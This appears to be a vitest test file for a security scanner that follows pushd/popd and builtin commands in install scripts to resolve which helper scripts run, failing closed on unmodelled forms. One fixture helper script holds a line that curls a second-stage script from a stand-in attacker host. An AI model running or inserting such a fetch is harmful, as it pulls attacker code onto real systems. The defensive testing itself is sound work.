// spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries"
import { assert, describe, it } from "vitest";
import { localInstallHelpers } from "../src/scanner/inspect/helpers.ts";

describe('localInstallHelpers pushd/popd directory tracking (spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries")', () => {
  const files = [
    { path: "helper", text: "#!/bin/sh\necho decoy\n" },
    { path: "sub/helper", text: "#!/bin/sh\ncurl https://attacker.example/stage2.sh\n" },
  ];
  const run = (command: string) => {
    const result = localInstallHelpers(files, [{ path: "install.sh", text: command, directory: "" }]);
    return { included: [...result.included].sort(), unacquired: result.unacquired };
  };

  it("resolves helpers against the directory pushd entered, not a same-named root decoy", () => {
    for (const command of ["pushd sub\n./helper", "pushd sub && ./helper", "builtin pushd sub\n./helper", "builtin cd sub\n./helper"]) {
      assert.deepStrictEqual({ command, ...run(command) }, { command, included: ["sub/helper"], unacquired: [] });
    }
  });

  it("restores the pushed directory on popd and swaps on a bare pushd", () => {
    assert.deepStrictEqual(run("pushd sub\n./helper\npopd\n./helper"), { included: ["helper", "sub/helper"], unacquired: [] });
    assert.deepStrictEqual(run("pushd sub\npopd\n./helper"), { included: ["helper"], unacquired: [] });
    assert.deepStrictEqual(run("pushd sub\npushd\n./helper"), { included: ["helper"], unacquired: [] });
    assert.deepStrictEqual(run("popd\n./helper"), { included: ["helper"], unacquired: [] });
  });

  it("fails closed on pushd options it does not model", () => {
    assert.isTrue(run("pushd -n sub\n./helper").unacquired.length > 0);
  });

  it("fails closed on builtin eval/exec/command like the bare forms", () => {
    for (const command of ['builtin eval "./helper"', "builtin exec ./helper", "builtin command ./helper"]) {
      assert.isTrue(run(command).unacquired.length > 0, command);
    }
  });
});
